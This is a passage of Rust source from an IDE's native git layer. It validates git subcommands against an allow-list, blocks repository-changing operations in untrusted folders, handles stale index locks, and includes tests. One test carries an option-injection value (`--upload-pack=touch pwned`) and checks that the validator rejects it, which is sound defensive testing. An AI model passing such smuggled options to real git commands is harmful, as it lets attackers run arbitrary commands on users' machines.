        "diff" | "add" | "status" => paths_inside(subcommand, positionals),
        "rm" if !flags.contains(&"--cached") => refuse("only --cached (unstaging) is allowed"),
        "rm" => paths_inside(subcommand, positionals),
        "restore" if !flags.contains(&"--staged") && !flags.contains(&"--worktree") => {
            refuse("only --staged (unstaging) and --worktree (discarding unstaged changes) are allowed")
        }
        // Always the files to restore, never "everything": a bare `git restore --worktree`
        // would discard every unstaged change in the repository, and nothing in Yavin asks for
        // that -- Discard All names the files it means.
        "restore" if positionals.is_empty() => {
            refuse("the files to restore have to be named, after --")
        }
        "restore" => paths_inside(subcommand, positionals),
        // One commit, and the paths of it to show.
        "show" => match positionals {
            [commit, paths @ ..] if is_commit_hash(commit) => paths_inside(subcommand, paths),
            _ => refuse("only `show <commit>` with paths inside the repository is allowed"),
        },
        // The index, by stage and path: `:<path>` or `:<stage>:<path>`, which is how a
        // conflicted file's sides are read. Never an object name, and never a path of its own.
        "cat-file" => match positionals {
            [spec] if index_spec_inside(spec) => Ok(()),
            _ => refuse("only an index entry (`:<path>` or `:<stage>:<path>`) is allowed"),
        },
        // merge/rebase additionally allow starting one against a plain, unambiguous branch
        // name ("Merge…"/"Rebase Branch…") -- never a refspec, and never combined with
        // --abort/--continue/--skip in the same call.
        "merge" | "rebase" => match (flags, positionals) {
            (["--abort"], []) | (["--continue"], []) | (["--skip"], []) => Ok(()),
            ([], [branch]) if !branch.is_empty() && !looks_like_refspec_or_url(branch) => Ok(()),
            _ => refuse(
                "only starting a merge/rebase onto an existing branch, or --abort/--continue/\
                 --skip on one already in progress, is allowed",
            ),
        },
        // Only the three resolution flags, each alone, and never a path or mailbox positional.
        "am" => match (flags, positionals) {
            (["--abort"], []) | (["--continue"], []) | (["--skip"], []) => Ok(()),
            _ => refuse("only --abort/--continue/--skip on an `am` already in progress is allowed"),
        },
        // Leaving a bisect, and nothing else: see the `rules_for` entry for why no other verb.
        "bisect" => match (flags, positionals) {
            ([], ["reset"]) => Ok(()),
            _ => refuse("only `bisect reset` is allowed"),
        },
        // Applying or undoing one commit. The target must be a plain object name, not an
        // arbitrary revision expression: `HEAD~5..HEAD` or `main..feature` would apply a whole
        // range in one step, which is a different and much larger operation than the single
        // commit the UI offers, and `-` style arguments could reach unlisted options.
        "cherry-pick" | "revert" => match (flags, positionals) {
            (["--abort"], []) | (["--continue"], []) | (["--skip"], []) => Ok(()),
            ([], [commit]) if is_commit_hash(commit) => Ok(()),
            _ => refuse(
                "only applying/reverting a single commit by hash, or --abort/--continue/--skip \
                 on one already in progress, is allowed",
            ),
        },
        // The graph's ref scope: the default (HEAD only), --all (every ref), a single named
        // branch, or the commits a scope resolved to -- never a refspec, and --all is never
        // combined with anything.
        //
        // The list of commit ids is how the graph pages through one history: Git is asked to
        // walk from exactly the commits the scope had when the first page was fetched, so a
        // ref that moves between two pages cannot change which commits the later pages are a
        // window into (GIT-9). They are ids and not names for that reason, and because an id
        // cannot be a revision range, a pathspec or an option.
        "log" if positionals.len() > 1 => {
            if positionals.len() > MAX_LOG_TIPS {
                return refuse("too many commits are named to walk from");
            }
            if flags.contains(&"--all") {
                return refuse("--all is not combined with commits to walk from");
            }
            if positionals.iter().all(|tip| is_commit_hash(tip)) {
                Ok(())
            } else {
                refuse("more than one starting point is allowed only as full commit hashes")
            }
        }
        "log" => match positionals {
            [] => Ok(()),
            [branch]
                if !flags.contains(&"--all")
                    && !branch.is_empty()
                    && !looks_like_refspec_or_url(branch) =>
            {
                Ok(())
            }
            _ => refuse("only the default history, --all, or a single branch name is allowed"),
        },
        _ => Ok(()),
    }
}

/// Whether `spec` reads one path out of the index: `:<path>`, or `:<stage>:<path>` with a
/// stage of 1, 2 or 3. The path itself must be inside the repository like any other.
fn index_spec_inside(spec: &str) -> bool {
    let Some(rest) = spec.strip_prefix(':') else {
        return false;
    };
    let path = match rest.split_once(':') {
        Some(("1" | "2" | "3", path)) => path,
        Some(_) => return false,
        None => rest,
    };
    is_path_inside(path)
}

/// `stash@{0}`, `stash@{12}` -- the only stash entry syntax `Repository` produces.
fn is_stash_ref(arg: &str) -> bool {
    arg.strip_prefix("stash@{")
        .and_then(|rest| rest.strip_suffix('}'))
        .is_some_and(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()))
}

/// Resolves which shared lock (if any) `args` requires against `repository_id`,
/// against real lock maps. Split out from `exec_on` because `git_exec` (the Tauri
/// command) must resolve this *before* handing off to `spawn_blocking` -- a
/// `tauri::State` borrow cannot cross that boundary (it isn't `'static`), unlike the
/// owned `Arc<Mutex<()>>` this returns, which can.
fn resolve_scope_lock(
    stash_locks: &StashLocks,
    network_locks: &NetworkLocks,
    repository_id: &str,
    args: &[String],
) -> Result<Option<Arc<Mutex<()>>>, String> {
    let Some(subcommand) = args.first() else {
        return Ok(None);
    };
    match operation_scope(subcommand, &args[1..]) {
        Scope::Stash => Ok(Some(lock_for(&stash_locks.0, repository_id)?)),
        Scope::Network => Ok(Some(lock_for(&network_locks.0, repository_id)?)),
        Scope::Read | Scope::WorktreeLocal => Ok(None),
    }
}

/// The full path an actual `git_exec` call takes: validate, then take whichever
/// shared lock this operation's scope required (already resolved by the caller via
/// `resolve_scope_lock`) before this worktree's own lock -- a fixed order every call
/// site uses, so no operation ever needs two locks acquired in different orders,
/// which is what would be needed to deadlock -- then run. Both lock acquisitions are
/// cancellable (`acquire_cancellable`): an operation cancelled while queued behind
/// another never acquires anything or spawns `git` at all. Shared by the Tauri
/// command and its tests.
fn exec_on(
    repo: &Repo,
    scope_lock: Option<Arc<Mutex<()>>>,
    args: &[String],
    input: Option<String>,
    cancel: Arc<AtomicBool>,
    trusted: bool,
) -> Result<ToolOutput, String> {
    let subcommand = args.first().ok_or("Missing Git subcommand")?;

    // EXT-33 E0.1 (F-G1): in an untrusted workspace, run only operations that read the
    // repository without changing it, reaching the network, or updating a ref -- so no hook,
    // filter, merge driver or network helper the repository configured ever runs. Everything
    // else is refused until the folder is trusted (as the language servers, checkers, tasks
    // and terminal already are), before the argument shape is even considered. The permitted
    // reads still run hardened (below).
    if !trusted && !untrusted_read_allowed(subcommand, &args[1..]) {
        return Err(RESTRICTED_GIT.into());
    }

    validate_args(subcommand, &args[1..])?;

    let _scope_guard = scope_lock
        .as_ref()
        .map(|lock| acquire_cancellable(lock, &cancel))
        .transpose()?;
    let scope = operation_scope(subcommand, &args[1..]);
    let read_only = matches!(scope, Scope::Read);
    let _worktree_guard = if read_only {
        None
    } else {
        Some(acquire_cancellable(&repo.lock, &cancel)?)
    };

    let args_ref: Vec<&str> = args.iter().map(String::as_str).collect();
    // The deadline follows what the operation does, not one clock for all of them (GIT-3).
    run_command(
        &repo.root,
        &args_ref,
        input,
        cancel,
        read_only,
        !trusted,
        deadline_for(scope),
    )
}

/// EXT-33 E0.1: the message for a Git operation refused because the workspace is not trusted.
/// TypeScript shows it as-is (`describeGitError` leaves unknown messages untouched).
pub(crate) const RESTRICTED_GIT: &str =
    "This folder is open in Restricted Mode, so Yavin changes its Git repository only after you trust the folder. Viewing history and changes still works.";

/// EXT-33 E0.1 (F-G1): whether `subcommand` may run in an untrusted workspace -- a pure read
/// that writes nothing, reaches no network and updates no ref. `operation_scope`'s `Read` set,
/// plus the read form of `symbolic-ref` (the current branch's name, which the view shows for
/// any repository). Anything not listed is refused: unknown is not trusted.
fn untrusted_read_allowed(subcommand: &str, rest: &[String]) -> bool {
    if matches!(operation_scope(subcommand, rest), Scope::Read) {
        return true;
    }
    // `symbolic-ref --short HEAD` / `symbolic-ref HEAD`: reading a symbolic ref. A second
    // positional (the value) would set it, so the read form has none.
    subcommand == "symbolic-ref"
        && !rest.iter().filter(|a| !a.starts_with('-')).nth(1).is_some()
        && !rest.iter().any(|a| a == "-d" || a == "--delete")
}

// Every extra parameter here is a distinct piece of Tauri-managed state
// (`State<'_, T>`), which is how Tauri commands receive them -- not something a
// smaller helper struct could reduce without fighting that convention.
#[allow(clippy::too_many_arguments)]
#[tauri::command]
pub async fn git_exec(
    app: AppHandle,
    state: State<'_, Repos>,
    trust: State<'_, crate::trust::Trust>,
    stash_locks: State<'_, StashLocks>,
    network_locks: State<'_, NetworkLocks>,
    jobs: State<'_, GitJobs>,
    watch: State<'_, crate::Watch>,
    repo_id: String,
    args: Vec<String>,
    input: Option<String>,
    id: String,
) -> Result<ToolOutput, String> {
    let repo = repo_of(&state, &repo_id)?;
    // EXT-33 E0.1 (F-G1): the trust of the repository being operated on (which may differ from
    // the open workspace folder); resolved before `spawn_blocking`, since `State` cannot cross
    // that boundary. An unreadable trust store is treated as not trusted.
    let trusted = crate::trust::is_path_trusted(&app, &trust, &repo.root).unwrap_or(false);
    // EXT-33 E0.3 (V2): refuse an untrusted operation here, before any bookkeeping. `exec_on`
    // gates again (so direct callers and the trusted path are covered), but doing it first
    // means a refused untrusted write never registers a `GitClean` expectation or a crash
    // intent -- which a concurrent watcher batch would otherwise honour by running the
    // weaker `operations::git_dirty` against this untrusted repository.
    let subcommand = args.first().ok_or("Missing Git subcommand")?;
    if !trusted && !untrusted_read_allowed(subcommand, &args[1..]) {
        return Err(RESTRICTED_GIT.into());
    }
    let scope_lock = resolve_scope_lock(&stash_locks, &network_locks, &repo.repository_id, &args)?;
    let reads_only = matches!(operation_scope(subcommand, &args[1..]), Scope::Read);
    let cancel = register_job(&jobs, &id, &repo_id, reads_only)?;
    // Removes this job's entry on every exit path below, including the `?` on the
    // next line -- `jobs` (a `State`, not `'static`) never crosses the
    // `spawn_blocking` boundary; only the `cancel` flag clone does.
    let _guard = JobGuard {
        jobs: &jobs,
        id: id.clone(),
    };
    // A command that writes the working tree is one Yavin operation: what it leaves there,
    // exactly as Git's index holds it, is credited to it (see `operations`). It fails -- and
    // is forgotten -- if Git does, including a merge stopped by conflicts.
    let operation = writes_worktree(&args).then(|| {
        let operation = watch.expected.begin(OperationKind::Git);
        operation.expect(clean_path_str(&repo.root), Expectation::GitClean);
        operation
    });
    // Recorded for crash recovery before Git runs; when it cannot be recorded at all, Git
    // still runs and recovery is reported as degraded (WS-3).
    let intent = match &operation {
        Some(operation) => crate::record_intent(
            &watch,
            operation.id(),
            OperationKind::Git,
            vec![Effect::new(
                clean_path_str(&repo.root),
                DiskState::Unknown,
                DiskState::Unknown,
            )],
        )?,
        None => None,
    };
    let result = tauri::async_runtime::spawn_blocking(move || {
        exec_on(&repo, scope_lock, &args, input, cancel, trusted)
    })
    .await
    .map_err(|e| e.to_string())
    .and_then(|ran| ran);
    if let Some(operation) = operation {
        match &result {
            Ok(output) if output.code == 0 => operation.complete(),
            _ => operation.fail(),
        }
    }
    if let Some(intent) = intent {
        intent.close();
    }
    result
}

/// How old `index.lock` has to be before Yavin will call it stale: long enough that a
/// command Yavin itself started milliseconds ago is never mistaken for a leftover, short
/// enough to be useful to someone staring at a repository they cannot commit to.
const STALE_LOCK_AGE: Duration = Duration::from_secs(10);

/// What `git_stale_lock` found: whether a lock file is there, and whether it looks like
/// nothing is using it.
#[derive(Serialize, Debug, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct StaleLock {
    /// Whether `index.lock` exists at all.
    pub present: bool,
    /// Whether it is old enough, and this repository quiet enough, to offer removing it.
    pub removable: bool,
    /// How many seconds old the file is, for the offer to say.
    pub age_seconds: u64,
    /// Why it is not removable, when it is not: shown as it is.
    pub reason: String,
}

/// Looks at `index.lock` after a command failed because of it (GIT-03).
///
/// Git leaves that file behind when a command is killed -- Task Manager, a power cut, a
/// crash -- and until it goes, every command that writes the index refuses with "Another
/// git process seems to be running in this repository". Git does not clear it for the user
/// and nothing in Yavin could either, so the repository stayed unusable until they found
/// the file themselves.
///
/// This only reports. It calls the lock removable when the file is older than
/// `STALE_LOCK_AGE` and Yavin has no job of its own registered against the repository --
/// the two things it can actually check. It cannot know about a `git` someone else
/// started, which is why removing it is a separate, explicit act (`git_remove_stale_lock`)
/// and the offer says so.
#[tauri::command]
pub async fn git_stale_lock(
    state: State<'_, Repos>,
    jobs: State<'_, GitJobs>,
    repo_id: String,
) -> Result<StaleLock, String> {
    let repo = repo_of(&state, &repo_id)?;
    look_at_lock(&repo, jobs_running_for(&jobs, &repo_id)?)
}

/// Whether Yavin has a Git job of its own registered against this repository.
fn jobs_running_for(jobs: &GitJobs, repo_id: &str) -> Result<bool, String> {
    let map = jobs.0.lock().map_err(|e| e.to_string())?;
    Ok(map.values().any(|entry| entry.repo_id == repo_id))
}

fn look_at_lock(repo: &Repo, busy: bool) -> Result<StaleLock, String> {
    let lock = git_dir_of(repo)?.join("index.lock");
    let age = match std::fs::metadata(&lock) {
        Ok(data) => data
            .modified()
            .ok()
            .and_then(|at| at.elapsed().ok())
            .unwrap_or_default(),
        Err(_) => {
            return Ok(StaleLock {
                present: false,
                removable: false,
                age_seconds: 0,
                reason: "There is no lock file: whatever held the repository has let go of it."
                    .into(),
            })
        }
    };
    let (removable, reason) = if busy {
        (
            false,
            "Yavin is running a Git command in this repository; wait for it to finish.".to_string(),
        )
    } else if age < STALE_LOCK_AGE {
        (
            false,
            "The lock was taken moments ago, so something is probably still using it.".to_string(),
        )
    } else {
        (true, String::new())
    };
    Ok(StaleLock {
        present: true,
        removable,
        age_seconds: age.as_secs(),
        reason,
    })
}

/// Removes a stale `index.lock`, having checked again that it is one (GIT-03).
///
/// The checks run here and not only in `git_stale_lock`, because between the offer being
/// shown and the user accepting it a command may have started: what is removed has to be
/// stale at the moment it is removed, not when it was described.
#[tauri::command]
pub async fn git_remove_stale_lock(
    state: State<'_, Repos>,
    jobs: State<'_, GitJobs>,
    repo_id: String,
) -> Result<String, String> {
    let repo = repo_of(&state, &repo_id)?;
    remove_lock(&repo, jobs_running_for(&jobs, &repo_id)?)
}

fn remove_lock(repo: &Repo, busy: bool) -> Result<String, String> {
    if busy {
        return Err(
            "Yavin started a Git command in this repository; the lock is not stale.".into(),
        );
    }
    let lock = git_dir_of(repo)?.join("index.lock");
    let age = std::fs::metadata(&lock)
        .map_err(|_| "There is no lock file to remove.".to_string())?
        .modified()
        .ok()
        .and_then(|at| at.elapsed().ok())
        .unwrap_or_default();
    if age < STALE_LOCK_AGE {
        return Err("The lock was taken moments ago; it is not stale.".into());
    }
    std::fs::remove_file(&lock).map_err(|error| format!("Cannot remove the lock file: {error}"))?;
    Ok("Removed the leftover lock file. Try the operation again.".into())
}

/// Cancels the operation the user is waiting on in one repository -- what the Source
/// Control panel's per-worktree Cancel button needs. `RepoStore` only ever has one
/// operation in flight at a time, so "this repository's operation" and "the current
/// operation" are the same thing, without TypeScript tracking individual operation ids.
/// An operation still waiting for its scope lock is already registered (before the lock
/// is taken), so it is cancelled too and never runs.
///
/// The reads running beside it are left alone: they are nobody's Cancel (GIT-03).
#[tauri::command]
pub fn git_cancel_repo(jobs: State<'_, GitJobs>, repo_id: String) -> Result<(), String> {
    cancel_jobs_for_repo(&jobs, &repo_id, false)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::test_scratch::Scratch;
    use std::{
        fs,
        sync::atomic::AtomicU64,
        time::{Duration, Instant, UNIX_EPOCH},
    };

    /// A nanosecond timestamp alone is not unique enough: this module's tests now
    /// create several temp dirs per test (a main fixture plus linked worktrees) and
    /// run in parallel, and Windows' clock resolution is coarser than a nanosecond --
    /// two threads calling `SystemTime::now()` can observe the same value. Mixing in
    /// a process-wide monotonic counter closes that collision window.
    fn temp_dir() -> Scratch {
        static COUNTER: AtomicU64 = AtomicU64::new(0);
        let sequence = COUNTER.fetch_add(1, Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!(
            "yavin_git_native_test_{}_{sequence}",
            std::time::SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        Scratch::new(dir)
    }

    /// A throwaway repository with one commit, returning its directory and a git runner.
    fn fixture() -> (Scratch, impl Fn(&[&str]) -> bool) {
        let dir = temp_dir();
        fs::create_dir_all(&dir).unwrap();
        let at = dir.to_path_buf();
        let git = move |args: &[&str]| {
            Command::new("git")
                .current_dir(&at)
                .args(args)
                .status()
                .unwrap()
                .success()
        };
        assert!(git(&["init", "-q"]));
        assert!(git(&["config", "user.email", "test@example.invalid"]));
        assert!(git(&["config", "user.name", "Yavin Test"]));
        assert!(git(&["config", "commit.gpgsign", "false"]));
        assert!(git(&["config", "core.autocrlf", "false"]));
        fs::write(dir.join("a.txt"), "base\n").unwrap();
        assert!(git(&["add", "a.txt"]));
        assert!(git(&["commit", "-qm", "base"]));
        (dir, git)
    }

    fn open(dir: &Path) -> Repo {
        let toplevel = discover_toplevel(dir).unwrap();
        let repository_id = discover_common_dir(&toplevel)
            .map(|p| clean_path_str(&p))
            .unwrap_or_else(|_| clean_path_str(&toplevel));
        Repo {
            root: toplevel,
            repository_id,
            lock: Mutex::new(()),
            git_dir: OnceLock::new(),
            holds: AtomicUsize::new(1),
        }
    }

    /// GIT-1: two editors open on one repository. Closing one of them used to remove the
    /// entry outright and cancel every job running against the repository -- including the
    /// other editor's, which kept a handle that no longer named anything.
    #[test]
    fn a_worktree_stays_open_while_anything_still_holds_it() {
        let (dir, _git) = fixture();
        let repos = Repos::default();
        let jobs = GitJobs::default();
        let first = register_repo(&repos, dir.to_path_buf()).unwrap();
        let second = register_repo(&repos, dir.to_path_buf()).unwrap();
        assert_eq!(
            first.repo_id, second.repo_id,
            "the second open is the same handle"
        );
        assert_eq!(repos.0.lock().unwrap().len(), 1, "one entry, not two");

        // One editor closes. The other's handle still names the repository.
        release_repo(&repos, &jobs, &first.repo_id).unwrap();
        assert!(
            repos.0.lock().unwrap().contains_key(&second.repo_id),
            "still open for whoever still holds it"
        );

        // The last hold takes it away.
        release_repo(&repos, &jobs, &second.repo_id).unwrap();
        assert!(
            repos.0.lock().unwrap().is_empty(),
            "the last hold closed it"
        );
        // Closing what is already closed is not an error, and takes nothing else with it.
        release_repo(&repos, &jobs, &second.repo_id).unwrap();
        let _ = fs::remove_dir_all(&dir);
    }

    fn args(items: &[&str]) -> Vec<String> {
        items.iter().map(|s| s.to_string()).collect()
    }

    /// Test convenience matching `exec_on`'s old (pre-scope-lock) call shape: fresh,
    /// throwaway lock maps every call, correct for every test that isn't itself
    /// exercising cross-call lock sharing (those construct `StashLocks`/
    /// `NetworkLocks` explicitly and share them across threads instead).
    fn exec(repo: &Repo, args: &[String], input: Option<String>) -> Result<ToolOutput, String> {
        let stash_locks = StashLocks::default();
        let network_locks = NetworkLocks::default();
        let scope_lock =
            resolve_scope_lock(&stash_locks, &network_locks, &repo.repository_id, args).unwrap();
        exec_on(
            repo,
            scope_lock,
            args,
            input,
            Arc::new(AtomicBool::new(false)),
            true,
        )
    }

    #[test]
    fn only_commands_that_write_the_working_tree_become_operations() {
        for writes in [
            &["switch", "main"][..],
            &["stash"],
            &["stash", "push", "-u"],
            &["stash", "pop"],
            &["stash", "apply"],
            &["restore", "--staged", "--worktree", "--", "a.txt"],
            &["rm", "--", "a.txt"],
            &["apply", "-R"],
            &["pull", "--ff-only"],
            &["merge", "--abort"],
            &["rebase", "--continue"],
            &["cherry-pick", "--abort"],
            &["revert", "--skip"],
        ] {
            assert!(writes_worktree(&args(writes)), "{writes:?}");
        }
        for reads_or_index_only in [
            &[][..],
            &["status"],
            &["diff"],
            &["add", "--", "a.txt"],
            &["commit", "-m", "x"],
            &["restore", "--staged", "--", "a.txt"],
            &["rm", "--cached", "--", "a.txt"],
            &["apply", "--cached"],
            &["reset", "--soft", "HEAD~1"],
            &["stash", "list"],
            &["stash", "drop"],
            &["fetch"],
            &["push"],
            &["branch", "-d", "x"],
        ] {
            assert!(
                !writes_worktree(&args(reads_or_index_only)),
                "{reads_or_index_only:?}"
            );
        }
    }

    /// The whole path `git_exec` takes for a switch: registered as an operation on the working
    /// tree, run through `exec_on`, completed -- and the files it checked out credited to it,
    /// while a file another program wrote meanwhile is not.
    #[test]
    fn a_switch_yavin_runs_is_credited_and_an_edit_made_meanwhile_is_not() {
        use ide_workspace::resource_events::{ChangeKind, ExpectedWrites, ResourceChange};
        let (dir, git) = fixture();
        assert!(git(&["switch", "-qc", "other"]));
        fs::write(dir.join("a.txt"), "other\n").unwrap();
        fs::write(dir.join("b.txt"), "b\n").unwrap();
        assert!(git(&["add", "."]));
        assert!(git(&["commit", "-qm", "other"]));
        assert!(git(&["switch", "-q", "-"]));
        let repo = open(&dir);
        let root = clean_path_str(&repo.root);

        let expected = ExpectedWrites::default();
        let switch = args(&["switch", "other"]);
        assert!(writes_worktree(&switch));
        let operation = expected.begin(OperationKind::Git);
        let id = operation.id();
        operation.expect(root.clone(), Expectation::GitClean);
        let ran = exec(&repo, &switch, None).unwrap();
        assert_eq!(ran.code, 0, "{}", ran.stderr);
        fs::write(repo.root.join("stray.txt"), "someone else\n").unwrap();
        operation.complete();

        let change = |kind, name: &str| ResourceChange {
            kind,
            path: format!("{root}/{name}"),
            from: None,
            operation: None,
        };
        let mut changes = vec![
            change(ChangeKind::Modified, "a.txt"),
            change(ChangeKind::Created, "b.txt"),
            change(ChangeKind::Created, "stray.txt"),
        ];
        expected.attribute_now(&mut changes);
        let credited: Vec<_> = changes.iter().map(|c| c.operation).collect();
        assert_eq!(credited, [Some(id), Some(id), None]);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_disallowed_flag_is_rejected_before_git_ever_runs() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        // This is exactly the option-injection shape a malicious "remote name" or
        // "branch name" could try to smuggle in; it must never reach `git push`.
        let result = exec(
            &repo,
            &args(&["push", "--upload-pack=touch pwned", "origin", "main"]),
            None,
        );
        let _ = fs::remove_dir_all(&dir);
        let error = result.unwrap_err();
        assert!(error.contains("not permitted"), "unexpected error: {error}");
    }

    #[test]
    fn a_value_flag_accepts_a_dash_prefixed_value_without_reinterpreting_it() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        fs::write(dir.join("a.txt"), "changed\n").unwrap();
        exec(&repo, &args(&["add", "a.txt"]), None).unwrap();
        // A commit message that happens to start with '-' is still just a message.
        let result = exec(&repo, &args(&["commit", "-m", "-not a flag"]), None);
        let _ = fs::remove_dir_all(&dir);
        assert!(result.is_ok());
    }

    #[test]
    fn a_pathspec_after_double_dash_may_itself_start_with_a_dash() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        fs::write(dir.join("-weird.txt"), "x\n").unwrap();
        let result = exec(&repo, &args(&["add", "--", "-weird.txt"]), None);
        let _ = fs::remove_dir_all(&dir);
        assert!(result.is_ok());
    }

    #[test]
    fn an_unsupported_subcommand_is_rejected() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        let result = exec(
            &repo,
            &args(&["config", "--global", "user.name", "x"]),
            None,
        );
        let _ = fs::remove_dir_all(&dir);
        assert!(result.unwrap_err().contains("not supported"));
    }

    /// The Git State & Synchronization plan's Race 6/7 -- a worktree directory
    /// disappearing externally (deleted, or moved out from under Yavin) mid-
    /// session -- must degrade to a clean Git-level error, never a panic or a
    /// silently-corrupted result.
    #[test]
    fn a_worktree_deleted_out_from_under_an_open_repo_fails_cleanly_not_a_panic() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        fs::remove_dir_all(&dir).unwrap();

        let result = exec(&repo, &args(&["status", "--porcelain=v1", "-z"]), None);

        assert!(
            result.is_err(),
            "a deleted worktree must fail, not silently return an empty (falsely-clean) status"
        );
    }

    #[test]
    fn opening_a_nested_subfolder_resolves_to_the_true_toplevel() {
        let (dir, git) = fixture();
        fs::create_dir_all(dir.join("nested/sub")).unwrap();
        fs::write(dir.join("nested/sub/b.txt"), "x\n").unwrap();
        assert!(git(&["add", "nested/sub/b.txt"]));
        assert!(git(&["commit", "-qm", "nested file"]));

        let toplevel = discover_toplevel(&dir.join("nested/sub")).unwrap();
        let root = dir.canonicalize().unwrap();
        let _ = fs::remove_dir_all(&dir);
        assert_eq!(
            toplevel, root,
            "a nested folder resolves to the real repo root"
        );
    }

    #[test]
    fn a_linked_worktree_shares_its_main_worktrees_common_directory() {
        let (dir, git) = fixture();
        let linked = temp_dir();
        assert!(git(&[
            "worktree",
            "add",
            linked.to_str().unwrap(),
            "-b",
            "feature",
        ]));

        let main_common = discover_common_dir(&dir);
        let linked_common = discover_common_dir(&linked);
        // discover_toplevel, by contrast, is expected to differ between them --
        // that's exactly why identity must key on the common dir, not the toplevel.
        let main_toplevel = discover_toplevel(&dir);
        let linked_toplevel = discover_toplevel(&linked);

        let _ = fs::remove_dir_all(&linked);
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(
            main_common.unwrap(),
            linked_common.unwrap(),
            "a linked worktree's common Git directory must match its main worktree's"
        );
        assert_ne!(
            main_toplevel.unwrap(),
            linked_toplevel.unwrap(),
            "a linked worktree's own toplevel must differ from the main worktree's"
        );
    }

    #[test]
    fn two_worktrees_of_one_repository_register_under_one_repository_id() {
        // GIT-12.1: the identity the frontend groups by now comes from here, so this is the
        // assertion that it actually groups. `register_repo` is what `git_open_repo` calls once
        // the path has been resolved, and is the part that can be exercised without Tauri state.
        let (dir, git) = fixture();
        let linked = temp_dir();
        assert!(git(&[
            "worktree",
            "add",
            linked.to_str().unwrap(),
            "-b",
            "feature",
        ]));

        let repos = Repos(Mutex::new(HashMap::new()));
        let main = register_repo(&repos, dir.to_path_buf());
        let feature = register_repo(&repos, linked.to_path_buf());

        let _ = fs::remove_dir_all(&linked);
        let _ = fs::remove_dir_all(&dir);

        let main = main.unwrap();
        let feature = feature.unwrap();
        assert_eq!(
            main.repository_id, feature.repository_id,
            "two worktrees of one repository must report one repository identity"
        );
        // And their own handles stay distinct -- grouping them is not merging them.
        assert_ne!(
            main.repo_id, feature.repo_id,
            "each worktree keeps its own handle"
        );
        // The identity is a canonical path, not whatever Git printed: `--git-common-dir` from the
        // main worktree is the relative `.git`, which would not match the linked worktree's
        // absolute form if it were passed through as text. That is the bug this closes.
        assert!(
            Path::new(&main.repository_id).is_absolute(),
            "the identity must be absolute, not Git's relative `.git`: {}",
            main.repository_id
        );
    }

    #[test]
    fn reopening_a_worktree_reports_the_identity_it_already_has() {
        // The identity is read back from the handle, so a second open of the same worktree cannot
        // report a different repository from the first -- which it could if each call recomputed
        // it and the lookup had started failing in between.
        let (dir, git) = fixture();
        assert!(git(&["status", "--porcelain"]));

        let repos = Repos(Mutex::new(HashMap::new()));
        let first = register_repo(&repos, dir.to_path_buf()).unwrap();
        let second = register_repo(&repos, dir.to_path_buf()).unwrap();

        let _ = fs::remove_dir_all(&dir);

        assert_eq!(first.repository_id, second.repository_id);
        assert_eq!(first.repo_id, second.repo_id);
    }

    #[test]
    fn a_worktree_is_ready_missing_or_invalid() {
        let (dir, git) = fixture();
        let linked = temp_dir();
        assert!(git(&[
            "worktree",
            "add",
            linked.to_str().unwrap(),
            "-b",
            "feature",
        ]));

        assert_eq!(probe_worktree(&dir), "ready");
        assert_eq!(probe_worktree(&linked), "ready");

        // The linked folder is deleted out from under the app.
        fs::remove_dir_all(&linked).unwrap();
        assert_eq!(probe_worktree(&linked), "missing");
        // The main worktree is unaffected.
        assert_eq!(probe_worktree(&dir), "ready");

        // A folder that exists but is no longer a work tree (its `.git` is gone).
        let plain = temp_dir();
        fs::create_dir_all(&plain).unwrap();
        assert_eq!(probe_worktree(&plain), "invalid");

        // A folder inside a *different* repository is not this worktree either.
        let inner = dir.join("inner");
        fs::create_dir_all(&inner).unwrap();
        assert_eq!(probe_worktree(&inner), "invalid");

        let _ = fs::remove_dir_all(&plain);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn worktree_list_porcelain_is_reachable_through_the_guarded_executor() {
        let (dir, git) = fixture();
        let linked = temp_dir();
        assert!(git(&[
            "worktree",
            "add",
            linked.to_str().unwrap(),
            "-b",
            "feature",
        ]));

        let repo = open(&dir);
        let output = exec(&repo, &args(&["worktree", "list", "--porcelain"]), None);
        // `-z` (NUL-terminated records, what TypeScript asks for first) is reachable too.
        let nul_output = exec(
            &repo,
            &args(&["worktree", "list", "--porcelain", "-z"]),
            None,
        );
        // Only `--porcelain` and `-z` are allow-listed; an unrelated flag must still be refused.
        let rejected = exec(&repo, &args(&["worktree", "list", "--bogus-flag"]), None);

        let _ = fs::remove_dir_all(&linked);
        let _ = fs::remove_dir_all(&dir);

        assert!(output.unwrap().stdout.contains("branch refs/heads/feature"));
        let nul_output = nul_output.unwrap().stdout;
        assert!(nul_output.contains("branch refs/heads/feature\0"));
        assert!(rejected.unwrap_err().contains("not permitted"));
    }

    #[test]
    fn cat_file_filters_applies_checkout_line_endings() {
        let (dir, git) = fixture();
        git(&["config", "core.autocrlf", "true"]);
        fs::write(dir.join("a.txt"), "one\ntwo\n").unwrap();
        assert!(git(&["add", "a.txt"]));
        let repo = open(&dir);
        let output = exec(&repo, &args(&["cat-file", "--filters", ":a.txt"]), None);
        let _ = fs::remove_dir_all(&dir);
        assert_eq!(output.unwrap().stdout, "one\r\ntwo\r\n");
    }

    #[test]
    fn an_interrupted_merge_is_reported_and_can_be_abandoned() {
        let (dir, git) = fixture();
        let main = String::from_utf8(
            Command::new("git")
                .current_dir(&dir)
                .args(["branch", "--show-current"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap();
        let main = main.trim().to_string();

        assert!(git(&["switch", "-qc", "other"]));
        fs::write(dir.join("a.txt"), "theirs\n").unwrap();
        assert!(git(&["commit", "-qam", "theirs"]));
        assert!(git(&["switch", "-q", &main]));
        fs::write(dir.join("a.txt"), "ours\n").unwrap();
        assert!(git(&["commit", "-qam", "ours"]));
        assert!(!git(&["merge", "other"]));

        let repo = open(&dir);
        let during = repo_state(&repo);
        let abort = exec(&repo, &args(&["merge", "--abort"]), None);
        let after = repo_state(&repo);
        let content = fs::read_to_string(dir.join("a.txt")).unwrap();
